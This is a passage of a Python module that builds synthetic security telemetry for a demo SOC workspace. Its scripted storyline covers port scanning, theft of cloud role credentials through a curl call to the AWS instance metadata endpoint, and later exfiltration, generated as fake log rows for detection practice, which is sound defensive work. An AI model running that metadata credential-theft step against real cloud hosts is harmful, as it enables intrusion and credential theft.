"""SAW Demo Workspace catalog (`contoso-global-sec-ws` — *Operation CloudPivot*).

Provides idempotent status/load/unload helpers AND the complete synthetic multi-cloud
telemetry dataset for Demo Workspace ``contoso-global-sec-ws`` (Customer ID
``00000000-0000-4000-8000-00000000c10d``).

Storyline — *Operation CloudPivot*:
  1. External threat actor ``198.51.100.77`` scans ``10.24.8.19`` (AWS EC2 ``i-0987fedc`` /
     ``prod-api-worker-02`` on ``eni-0abc1234``) — 1,390 REJECT probes + 30 ACCEPT TCP/8443
     sessions transferring 48.2 MB (``AWSVPCFlow``).
  2. Exploited Java service on ``prod-api-worker-02`` spawns ``curl`` to AWS IMDSv1
     ``http://169.254.169.254/latest/meta-data/iam/security-credentials/ProdWorkerRole``
     (``DeviceProcessEvents``, ``DeviceNetworkEvents``).
  3. Actor replays stolen ``ProdWorkerRole`` STS credentials from ``198.51.100.77`` in
     ``AWSCloudTrail``: ``ListBuckets``, ``GetSecretValue`` on ``prod/contoso-entra-sync``,
     and ``GetObject`` exfiltration on ``s3://contoso-customer-exports``.
  4. Using synced credentials, actor performs 18 failed sign-ins (``50126``) + 1 successful
     sign-in (``0``) + non-interactive token replay as VIP user ``alex@contoso.com`` from
     ``198.51.100.77`` (``SigninLogs``, ``AADNonInteractiveUserSignInLogs``,
     ``BehaviorAnalytics`` priority 8 with ``FirstTimeISP`` / ``FirstTimeCountry``).
  5. Actor enumerates Azure subscriptions (``AzureActivity``), pivots via ``vm-jump-01``
     PowerShell, and executes ``SecretGet`` against ``kv-contoso-nonprod`` (``AzureDiagnostics``).
  6. Companion SOC engineering artifacts:
     - Incident ``#4821`` (High, Active CloudPivot), Incident ``#4819`` (Medium, Impossible
       Travel), Incident ``#4815`` + 9 siblings closed ``FalsePositive`` (x10) + 1 ``TruePositive``
       on ``Suspicious AWS S3 Enumeration`` (nightly ``BackupRole``) for Rule Tuner.
     - ``CommonSecurityLog`` +64 GB/day noisy DNS port-53 spike on ``fw-dc-01``.
     - ``LegacyProxy_CL`` Zombie Table (42 GB/day, 0 Analytics Rules referencing it).
     - ``BasicContainerLogs_CL`` (``plan="Basic"``) for paid-scan guardrail enforcement.
     - ``Heartbeat`` showing ``CiscoASA-Branch-EU`` flatlined 19 hours ago.
"""
from __future__ import annotations

import json
import time
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any

from app.core import jsonstore

DEMO_WORKSPACE_ID = "contoso-global-sec-ws"
DEMO_WORKSPACE_NAME = "Contoso Global Security Workspace (Demo)"
DEMO_CUSTOMER_ID = "00000000-0000-4000-8000-00000000c10d"
DEMO_SUBSCRIPTION_ID = "00000000-0000-4000-8000-00000000a1b2"
DEMO_RESOURCE_GROUP = "rg-contoso-secops-demo"
DEMO_TENANT_GUID = "00000000-0000-4000-8000-000000007e9a"

ATTACKER_IP = "198.51.100.77"
SCANNER_IP = "192.0.2.250"
VICTIM_AWS_IP = "10.24.8.19"
VICTIM_HOST = "prod-api-worker-02"
VICTIM_INSTANCE_ID = "i-0987fedc"
VICTIM_ENI = "eni-0abc1234"
VICTIM_ROLE_ARN = "arn:aws:iam::123456789012:role/ProdWorkerRole"
BACKUP_ROLE_ARN = "arn:aws:iam::123456789012:role/BackupRole"
VICTIM_UPN = "alex@contoso.com"
JUMP_HOST = "vm-jump-01"
KEYVAULT_NAME = "kv-contoso-nonprod"
AZURE_VM_HOST = "vm00001"
AZURE_VM_IP = "10.20.4.11"
AZURE_VM_MI_NAME = "mi-vm00001-prod-data"
AZURE_VM_MI_ID = "00000000-0000-4000-8000-00000000a001"
AZURE_PROD_KV = "kv-contoso-prod-vault"
AZURE_PROD_STORAGE = "stcontosoprodledger"
AZURE_SQL_VM = "vm-sql-prod-01"

_STATE_PATH = Path(__file__).resolve().parents[1] / ".data" / "demo_workspace.json"

# Table metadata: plan, retention_days, avg_daily_gb, is_billable, is_asim_parser, columns, sample_dynamic_keys
DEMO_TABLE_METADATA: dict[str, dict[str, Any]] = {
    "AWSVPCFlow": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 18.5,
        "is_billable": True,
        "solution": "AWS",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("Version", "int"),
            ("AccountId", "string"),
            ("InterfaceId", "string"),
            ("InstanceId", "string"),
            ("SrcIpAddr", "string"),
            ("DstIpAddr", "string"),
            ("SrcPortNumber", "int"),
            ("DstPortNumber", "int"),
            ("Protocol", "int"),
            ("Packets", "long"),
            ("Bytes", "long"),
            ("Action", "string"),
            ("LogStatus", "string"),
            ("AwsRegion", "string"),
            ("VpcId", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "AWSCloudTrail": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 3.4,
        "is_billable": True,
        "solution": "AWS",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("EventName", "string"),
            ("EventSource", "string"),
            ("AwsRegion", "string"),
            ("SourceIpAddress", "string"),
            ("UserAgent", "string"),
            ("UserIdentityType", "string"),
            ("UserIdentityArn", "string"),
            ("UserIdentityUserName", "string"),
            ("UserIdentityAccessKeyId", "string"),
            ("SessionMfaAuthenticated", "string"),
            ("RequestParameters", "dynamic"),
            ("ResponseElements", "dynamic"),
            ("ErrorCode", "string"),
            ("ErrorMessage", "string"),
            ("RecipientAccountId", "string"),
            ("ReadOnly", "bool"),
        ],
        "sample_dynamic_keys": {
            "RequestParameters": ["secretId", "bucketName", "key", "roleName", "policyName"],
            "ResponseElements": ["credentials", "assumedRoleUser"],
        },
    },
    "AWSGuardDuty": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 0.25,
        "is_billable": True,
        "solution": "AWS",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("FindingId", "string"),
            ("ActivityType", "string"),
            ("Title", "string"),
            ("Description", "string"),
            ("Severity", "real"),
            ("SeverityLabel", "string"),
            ("AccountId", "string"),
            ("AwsRegion", "string"),
            ("ResourceType", "string"),
            ("InstanceId", "string"),
            ("RemoteIpAddress", "string"),
            ("LocalIpAddress", "string"),
            ("UserIdentityArn", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "SecurityAlert": {
        "plan": "Analytics",
        "retention_days": 180,
        "daily_gb": 0.15,
        "is_billable": False,
        "solution": "SecurityInsights",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("SystemAlertId", "string"),
            ("AlertName", "string"),
            ("DisplayName", "string"),
            ("AlertSeverity", "string"),
            ("Status", "string"),
            ("ProductName", "string"),
            ("VendorName", "string"),
            ("ProviderName", "string"),
            ("Description", "string"),
            ("CompromisedEntity", "string"),
            ("Tactics", "string"),
            ("Techniques", "string"),
            ("Entities", "dynamic"),
            ("ExtendedProperties", "dynamic"),
        ],
        "sample_dynamic_keys": {
            "Entities": ["Type", "Address", "Name", "HostName", "ResourceId"],
            "ExtendedProperties": ["IncidentNumber", "SourceIpAddress", "RoleArn"],
        },
    },
    "SecurityIncident": {
        "plan": "Analytics",
        "retention_days": 180,
        "daily_gb": 0.05,
        "is_billable": False,
        "solution": "SecurityInsights",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("IncidentNumber", "int"),
            ("IncidentName", "string"),
            ("Title", "string"),
            ("Description", "string"),
            ("Severity", "string"),
            ("Status", "string"),
            ("Classification", "string"),
            ("ClassificationReason", "string"),
            ("ClassificationComment", "string"),
            ("Owner", "dynamic"),
            ("AlertIds", "dynamic"),
            ("Labels", "dynamic"),
            ("FirstActivityTime", "datetime"),
            ("LastActivityTime", "datetime"),
            ("CreatedTime", "datetime"),
            ("LastModifiedTime", "datetime"),
            ("ClosedTime", "datetime"),
            ("AdditionalData", "dynamic"),
        ],
        "sample_dynamic_keys": {
            "Owner": ["userPrincipalName", "assignedTo"],
            "AdditionalData": ["alertsCount", "tactics", "techniques", "alertProductNames"],
        },
    },
    "SigninLogs": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 4.2,
        "is_billable": True,
        "solution": "AzureActiveDirectory",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("UserPrincipalName", "string"),
            ("UserDisplayName", "string"),
            ("UserId", "string"),
            ("IPAddress", "string"),
            ("ResultType", "string"),
            ("ResultDescription", "string"),
            ("AppDisplayName", "string"),
            ("ClientAppUsed", "string"),
            ("ConditionalAccessStatus", "string"),
            ("RiskLevelDuringSignIn", "string"),
            ("Location", "string"),
            ("LocationDetails", "dynamic"),
            ("MfaDetail", "dynamic"),
            ("UserAgent", "string"),
            ("CorrelationId", "string"),
        ],
        "sample_dynamic_keys": {
            "LocationDetails": ["countryOrRegion", "city", "state"],
            "MfaDetail": ["authMethod", "authDetail"],
        },
    },
    "AADNonInteractiveUserSignInLogs": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 6.8,
        "is_billable": True,
        "solution": "AzureActiveDirectory",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("UserPrincipalName", "string"),
            ("IPAddress", "string"),
            ("ResultType", "string"),
            ("AppDisplayName", "string"),
            ("ResourceDisplayName", "string"),
            ("ClientAppUsed", "string"),
            ("ConditionalAccessStatus", "string"),
            ("Location", "string"),
            ("UserAgent", "string"),
            ("CorrelationId", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "AuditLogs": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 1.1,
        "is_billable": True,
        "solution": "AzureActiveDirectory",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("OperationName", "string"),
            ("Category", "string"),
            ("Result", "string"),
            ("UserPrincipalName", "string"),
            ("IPAddress", "string"),
            ("InitiatedBy", "dynamic"),
            ("TargetResources", "dynamic"),
            ("CorrelationId", "string"),
        ],
        "sample_dynamic_keys": {
            "InitiatedBy": ["user", "app"],
            "TargetResources": ["displayName", "type", "id"],
        },
    },
    "BehaviorAnalytics": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 0.8,
        "is_billable": True,
        "solution": "SecurityInsights",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("UserPrincipalName", "string"),
            ("UserName", "string"),
            ("SourceIPAddress", "string"),
            ("SourceIPLocation", "string"),
            ("ActionType", "string"),
            ("ActivityType", "string"),
            ("InvestigationPriority", "int"),
            ("ActivityInsights", "dynamic"),
            ("UsersInsights", "dynamic"),
            ("DevicesInsights", "dynamic"),
        ],
        "sample_dynamic_keys": {
            "ActivityInsights": ["FirstTimeISP", "FirstTimeCountry", "UncommonAppForUser"],
            "UsersInsights": ["IsVIPUser", "BlastRadius"],
        },
    },
    "AzureActivity": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 1.6,
        "is_billable": False,
        "solution": "AzureActivity",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("OperationNameValue", "string"),
            ("CategoryValue", "string"),
            ("ActivityStatusValue", "string"),
            ("Caller", "string"),
            ("CallerIpAddress", "string"),
            ("SubscriptionId", "string"),
            ("ResourceGroup", "string"),
            ("ResourceProviderValue", "string"),
            ("ResourceId", "string"),
            ("Properties", "dynamic"),
        ],
        "sample_dynamic_keys": {"Properties": ["statusCode", "entity", "message"]},
    },
    "AzureDiagnostics": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 5.1,
        "is_billable": True,
        "solution": "LogManagement",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("ResourceProvider", "string"),
            ("ResourceType", "string"),
            ("Resource", "string"),
            ("ResourceGroup", "string"),
            ("Category", "string"),
            ("OperationName", "string"),
            ("ResultType", "string"),
            ("CallerIPAddress", "string"),
            ("identity_claim_upn_s", "string"),
            ("id_s", "string"),
            ("httpStatusCode_d", "int"),
            ("ResourceId", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "DeviceProcessEvents": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 12.0,
        "is_billable": True,
        "solution": "MicrosoftDefenderForEndpoint",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("DeviceId", "string"),
            ("DeviceName", "string"),
            ("AccountName", "string"),
            ("AccountUpn", "string"),
            ("ActionType", "string"),
            ("FileName", "string"),
            ("FolderPath", "string"),
            ("ProcessCommandLine", "string"),
            ("SHA256", "string"),
            ("InitiatingProcessFileName", "string"),
            ("InitiatingProcessCommandLine", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "DeviceNetworkEvents": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 14.0,
        "is_billable": True,
        "solution": "MicrosoftDefenderForEndpoint",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("DeviceId", "string"),
            ("DeviceName", "string"),
            ("ActionType", "string"),
            ("RemoteIP", "string"),
            ("RemotePort", "int"),
            ("RemoteUrl", "string"),
            ("LocalIP", "string"),
            ("LocalPort", "int"),
            ("Protocol", "string"),
            ("InitiatingProcessFileName", "string"),
            ("InitiatingProcessAccountName", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "CommonSecurityLog": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 32.2,
        "is_billable": True,
        "solution": "SecurityInsights",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("DeviceVendor", "string"),
            ("DeviceProduct", "string"),
            ("Computer", "string"),
            ("Activity", "string"),
            ("DeviceAction", "string"),
            ("SourceIP", "string"),
            ("SourcePort", "int"),
            ("DestinationIP", "string"),
            ("DestinationPort", "int"),
            ("Protocol", "string"),
            ("SentBytes", "long"),
            ("ReceivedBytes", "long"),
            ("RequestURL", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "LegacyProxy_CL": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 42.0,
        "is_billable": True,
        "solution": "CustomLogs",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("ClientIP_s", "string"),
            ("Url_s", "string"),
            ("HttpStatus_d", "int"),
            ("BytesSent_d", "long"),
            ("ProxyNode_s", "string"),
            ("UserAgent_s", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "BasicContainerLogs_CL": {
        "plan": "Basic",
        "retention_days": 30,
        "daily_gb": 85.0,
        "is_billable": True,
        "solution": "ContainerInsights",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("PodName_s", "string"),
            ("Namespace_s", "string"),
            ("Container_s", "string"),
            ("LogEntry_s", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "ThreatIntelIndicators": {
        "plan": "Analytics",
        "retention_days": 180,
        "daily_gb": 0.05,
        "is_billable": False,
        "solution": "SecurityInsights",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("IndicatorId", "string"),
            ("ObservableKey", "string"),
            ("ObservableValue", "string"),
            ("NetworkIP", "string"),
            ("DomainName", "string"),
            ("Url", "string"),
            ("FileHashValue", "string"),
            ("IsActive", "bool"),
            ("ConfidenceScore", "int"),
            ("ThreatType", "string"),
            ("TlpLevel", "string"),
            ("Description", "string"),
            ("SourceSystem", "string"),
            ("ExpirationDateTime", "datetime"),
            ("Tags", "dynamic"),
        ],
        "sample_dynamic_keys": {},
    },
    "Watchlist": {
        "plan": "Analytics",
        "retention_days": 365,
        "daily_gb": 0.01,
        "is_billable": False,
        "solution": "SecurityInsights",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("WatchlistAlias", "string"),
            ("WatchlistName", "string"),
            ("SearchKey", "string"),
            ("WatchlistItem", "dynamic"),
            ("IsDeleted", "bool"),
        ],
        "sample_dynamic_keys": {
            "WatchlistItem": [
                "UserPrincipalName",
                "IPAddress",
                "HostName",
                "CloudResourceId",
                "Department",
                "Criticality",
                "Authorized",
            ]
        },
    },
    "Usage": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 0.02,
        "is_billable": False,
        "solution": "LogManagement",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("DataType", "string"),
            ("Solution", "string"),
            ("Quantity", "real"),
            ("QuantityUnit", "string"),
            ("IsBillable", "bool"),
        ],
        "sample_dynamic_keys": {},
    },
    "Heartbeat": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 0.08,
        "is_billable": False,
        "solution": "LogManagement",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("Computer", "string"),
            ("ComputerIP", "string"),
            ("OSType", "string"),
            ("Category", "string"),
            ("Version", "string"),
            ("SourceComputerId", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "CloudAppEvents": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 0.32,
        "is_billable": True,
        "solution": "MicrosoftDefenderForCloudApps",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("Application", "string"),
            ("ActionType", "string"),
            ("AccountDisplayName", "string"),
            ("AccountId", "string"),
            ("AccountObjectId", "string"),
            ("IPAddress", "string"),
            ("CountryCode", "string"),
            ("ObjectName", "string"),
            ("IsAdminOperation", "bool"),
            ("IsAnonymousProxy", "bool"),
            ("RawEventData", "dynamic"),
        ],
        "sample_dynamic_keys": {},
    },
    "AADServicePrincipalSignInLogs": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 0.28,
        "is_billable": True,
        "solution": "AzureActiveDirectory",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("ServicePrincipalName", "string"),
            ("ServicePrincipalId", "string"),
            ("AppId", "string"),
            ("IPAddress", "string"),
            ("ResultType", "string"),
            ("ResourceDisplayName", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "_Im_NetworkSession": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 0.0,
        "is_billable": False,
        "is_asim_parser": True,
        "solution": "ASIM",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("EventVendor", "string"),
            ("EventProduct", "string"),
            ("SrcIpAddr", "string"),
            ("DstIpAddr", "string"),
            ("DstPortNumber", "int"),
            ("NetworkProtocol", "string"),
            ("EventResult", "string"),
            ("DstBytes", "long"),
            ("DvcHostname", "string"),
            ("Type", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "_Im_Authentication": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 0.0,
        "is_billable": False,
        "is_asim_parser": True,
        "solution": "ASIM",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("EventVendor", "string"),
            ("EventProduct", "string"),
            ("TargetUsername", "string"),
            ("UserPrincipalName", "string"),
            ("SrcIpAddr", "string"),
            ("EventResult", "string"),
            ("EventResultDetails", "string"),
            ("TargetAppName", "string"),
            ("Type", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "_Im_ProcessEvent": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 0.0,
        "is_billable": False,
        "is_asim_parser": True,
        "solution": "ASIM",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("EventVendor", "string"),
            ("EventProduct", "string"),
            ("DvcHostname", "string"),
            ("ActorUsername", "string"),
            ("TargetProcessName", "string"),
            ("TargetProcessCommandLine", "string"),
            ("ActingProcessName", "string"),
            ("TargetProcessSHA256", "string"),
            ("Type", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "GCPAuditLogs": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 0.42,
        "is_billable": True,
        "solution": "GCP",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("ProjectId", "string"),
            ("ServiceName", "string"),
            ("MethodName", "string"),
            ("ResourceName", "string"),
            ("PrincipalEmail", "string"),
            ("CallerIp", "string"),
            ("CallerSuppliedUserAgent", "string"),
            ("Severity", "string"),
            ("StatusMessage", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "DeviceRegistryEvents": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 0.35,
        "is_billable": True,
        "solution": "MicrosoftDefenderForEndpoint",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("DeviceId", "string"),
            ("DeviceName", "string"),
            ("ActionType", "string"),
            ("RegistryKey", "string"),
            ("RegistryValueName", "string"),
            ("RegistryValueData", "string"),
            ("InitiatingProcessAccountName", "string"),
            ("InitiatingProcessFileName", "string"),
            ("InitiatingProcessCommandLine", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "Syslog": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 0.55,
        "is_billable": True,
        "solution": "LogManagement",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("Computer", "string"),
            ("HostIP", "string"),
            ("Facility", "string"),
            ("SeverityLevel", "string"),
            ("ProcessName", "string"),
            ("SyslogMessage", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "KubernetesAudit_CL": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 0.28,
        "is_billable": True,
        "solution": "CustomLogs",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("ClusterName_s", "string"),
            ("Namespace_s", "string"),
            ("PodName_s", "string"),
            ("Verb_s", "string"),
            ("Resource_s", "string"),
            ("Command_s", "string"),
            ("User_s", "string"),
            ("SourceIP_s", "string"),
            ("ResponseStatus_d", "int"),
        ],
        "sample_dynamic_keys": {},
    },
    "StorageBlobLogs": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 2.4,
        "is_billable": True,
        "solution": "AzureStorage",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("AccountName", "string"),
            ("OperationName", "string"),
            ("StatusCode", "int"),
            ("StatusText", "string"),
            ("CallerIpAddress", "string"),
            ("AuthenticationType", "string"),
            ("RequesterObjectId", "string"),
            ("RequesterUpn", "string"),
            ("Uri", "string"),
            ("ObjectKey", "string"),
            ("ResponseBodySize", "long"),
            ("RequestBodySize", "long"),
            ("UserAgentHeader", "string"),
            ("_ResourceId", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "AADManagedIdentitySignInLogs": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 0.65,
        "is_billable": True,
        "solution": "AzureActiveDirectory",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("ServicePrincipalId", "string"),
            ("ServicePrincipalName", "string"),
            ("AppId", "string"),
            ("ResourceDisplayName", "string"),
            ("ResourceIdentity", "string"),
            ("ResultType", "string"),
            ("ResultDescription", "string"),
            ("IPAddress", "string"),
            ("CorrelationId", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "DeviceFileEvents": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 3.2,
        "is_billable": True,
        "solution": "MicrosoftDefenderForEndpoint",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("DeviceId", "string"),
            ("DeviceName", "string"),
            ("ActionType", "string"),
            ("FileName", "string"),
            ("FolderPath", "string"),
            ("FileSize", "long"),
            ("SHA256", "string"),
            ("InitiatingProcessAccountName", "string"),
            ("InitiatingProcessFileName", "string"),
            ("InitiatingProcessCommandLine", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "DeviceLogonEvents": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 0.9,
        "is_billable": True,
        "solution": "MicrosoftDefenderForEndpoint",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("DeviceId", "string"),
            ("DeviceName", "string"),
            ("ActionType", "string"),
            ("LogonType", "string"),
            ("AccountName", "string"),
            ("AccountDomain", "string"),
            ("RemoteIP", "string"),
            ("RemotePort", "int"),
            ("RemoteDeviceName", "string"),
            ("Protocol", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "DeviceInfo": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 0.18,
        "is_billable": True,
        "solution": "MicrosoftDefenderForEndpoint",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("DeviceId", "string"),
            ("DeviceName", "string"),
            ("PublicIP", "string"),
            ("OSPlatform", "string"),
            ("OSVersion", "string"),
            ("CloudPlatform", "string"),
            ("SubscriptionId", "string"),
            ("MachineGroup", "string"),
            ("ExposureLevel", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "AZFWNetworkRule": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 4.6,
        "is_billable": True,
        "solution": "AzureFirewall",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("Protocol", "string"),
            ("SourceIp", "string"),
            ("SourcePort", "int"),
            ("DestinationIp", "string"),
            ("DestinationPort", "int"),
            ("Action", "string"),
            ("RuleCollection", "string"),
            ("Rule", "string"),
            ("SentBytes", "long"),
            ("ReceivedBytes", "long"),
        ],
        "sample_dynamic_keys": {},
    },
    "AZFWApplicationRule": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 1.9,
        "is_billable": True,
        "solution": "AzureFirewall",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("Protocol", "string"),
            ("SourceIp", "string"),
            ("SourcePort", "int"),
            ("Fqdn", "string"),
            ("TargetUrl", "string"),
            ("Action", "string"),
            ("RuleCollection", "string"),
            ("Rule", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "OfficeActivity": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 1.4,
        "is_billable": True,
        "solution": "Office365",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("OfficeWorkload", "string"),
            ("Operation", "string"),
            ("ResultStatus", "string"),
            ("UserId", "string"),
            ("ClientIP", "string"),
            ("OfficeObjectId", "string"),
            ("SourceFileName", "string"),
            ("UserAgent", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "SecurityEvent": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 5.8,
        "is_billable": True,
        "solution": "SecurityEvents",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("Computer", "string"),
            ("EventID", "int"),
            ("Activity", "string"),
            ("Account", "string"),
            ("AccountType", "string"),
            ("LogonType", "int"),
            ("IpAddress", "string"),
            ("Process", "string"),
            ("CommandLine", "string"),
        ],
        "sample_dynamic_keys": {},
    },
}

from app.demo_sentinel_extensions import (  # noqa: E402
    DEMO_EXTENSION_TABLE_METADATA as _DEMO_EXT_META,
    build_demo_extension_rows as _build_demo_ext_rows,
)

DEMO_TABLE_METADATA.update(_DEMO_EXT_META)

_DATASET_CACHE: tuple[float, dict[str, list[dict[str, Any]]]] | None = None
_CACHE_TTL_S = 30.0


def all_demo_ids() -> list[str]:
    return [DEMO_WORKSPACE_ID]


def invalidate_demo_dataset_cache() -> None:
    """Clear the memoized synthetic telemetry dataset so fresh timestamps are generated."""
    global _DATASET_CACHE
    _DATASET_CACHE = None


def _iso(dt: datetime) -> str:
    return dt.astimezone(timezone.utc).isoformat().replace("+00:00", "Z")


def build_demo_dataset(now: datetime | None = None) -> dict[str, list[dict[str, Any]]]:
    """Generate the cohesive *Operation CloudPivot* multi-cloud dataset relative to ``now``."""
    global _DATASET_CACHE
    if now is None:
        mono = time.monotonic()
        if _DATASET_CACHE is not None and (mono - _DATASET_CACHE[0]) < _CACHE_TTL_S:
            return _DATASET_CACHE[1]
        ref = datetime.now(timezone.utc).replace(microsecond=0)
    else:
        ref = now.astimezone(timezone.utc).replace(microsecond=0)

    def ago(*, days: int = 0, hours: int = 0, minutes: int = 0, seconds: int = 0) -> str:
        return _iso(ref - timedelta(days=days, hours=hours, minutes=minutes, seconds=seconds))

    # ------------------------------------------------------------------ 1. AWSVPCFlow
    # 1,390 REJECT port-scan probes + 30 ACCEPT sessions on TCP 8443 transferring 48.2 MB
    # (50,541,363 bytes = 48.2 * 1024 * 1024) on eni-0abc1234 + 90 normal VPC flows.
    scanned_ports = [
        21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 389, 443, 445, 1433,
        1521, 2375, 3306, 3389, 5432, 5601, 6379, 7001, 8000, 8080, 8443,
        8888, 9000, 9090, 9200, 27017,
    ]
    vpc_rows: list[dict[str, Any]] = []
    for idx in range(1390):
        dport = scanned_ports[idx % len(scanned_ports)]
        if dport == 8443:
            dport = 8081
        vpc_rows.append({
            "TimeGenerated": ago(hours=3, minutes=35, seconds=-(idx % 900)),
            "Version": 2,
            "AccountId": "123456789012",
            "InterfaceId": VICTIM_ENI,
            "InstanceId": VICTIM_INSTANCE_ID,
            "SrcIpAddr": ATTACKER_IP,
            "DstIpAddr": VICTIM_AWS_IP,
            "SrcPortNumber": 40000 + (idx % 20000),
            "DstPortNumber": dport,
            "Protocol": 6,
            "Packets": 1,
            "Bytes": 60,
            "Action": "REJECT",
            "LogStatus": "OK",
            "AwsRegion": "us-east-1",
            "VpcId": "vpc-0contoso01",
        })

    # 30 ACCEPT sessions totaling exactly 50,541,363 bytes (48.2 MiB)
    per_flow_bytes = 1684712
    remainder_bytes = 50541363 - (per_flow_bytes * 29)
    for idx in range(30):
        vpc_rows.append({
            "TimeGenerated": ago(hours=3, minutes=15 - (idx // 2), seconds=-(idx * 7)),
            "Version": 2,
            "AccountId": "123456789012",
            "InterfaceId": VICTIM_ENI,
            "InstanceId": VICTIM_INSTANCE_ID,
            "SrcIpAddr": ATTACKER_IP,
            "DstIpAddr": VICTIM_AWS_IP,
            "SrcPortNumber": 51200 + idx,
            "DstPortNumber": 8443,
            "Protocol": 6,
            "Packets": 1180,
            "Bytes": remainder_bytes if idx == 29 else per_flow_bytes,
            "Action": "ACCEPT",
            "LogStatus": "OK",
            "AwsRegion": "us-east-1",
            "VpcId": "vpc-0contoso01",
        })

    # Authorized Qualys scanner + normal internal service traffic (90 rows)
    for idx in range(30):
        vpc_rows.append({
            "TimeGenerated": ago(hours=6, minutes=idx),
            "Version": 2,
            "AccountId": "123456789012",
            "InterfaceId": VICTIM_ENI,
            "InstanceId": VICTIM_INSTANCE_ID,
            "SrcIpAddr": SCANNER_IP,
            "DstIpAddr": VICTIM_AWS_IP,
            "SrcPortNumber": 38100 + idx,
            "DstPortNumber": 443 if idx % 2 == 0 else 8443,
            "Protocol": 6,
            "Packets": 6,
            "Bytes": 480,
            "Action": "ACCEPT" if idx % 3 == 0 else "REJECT",
            "LogStatus": "OK",
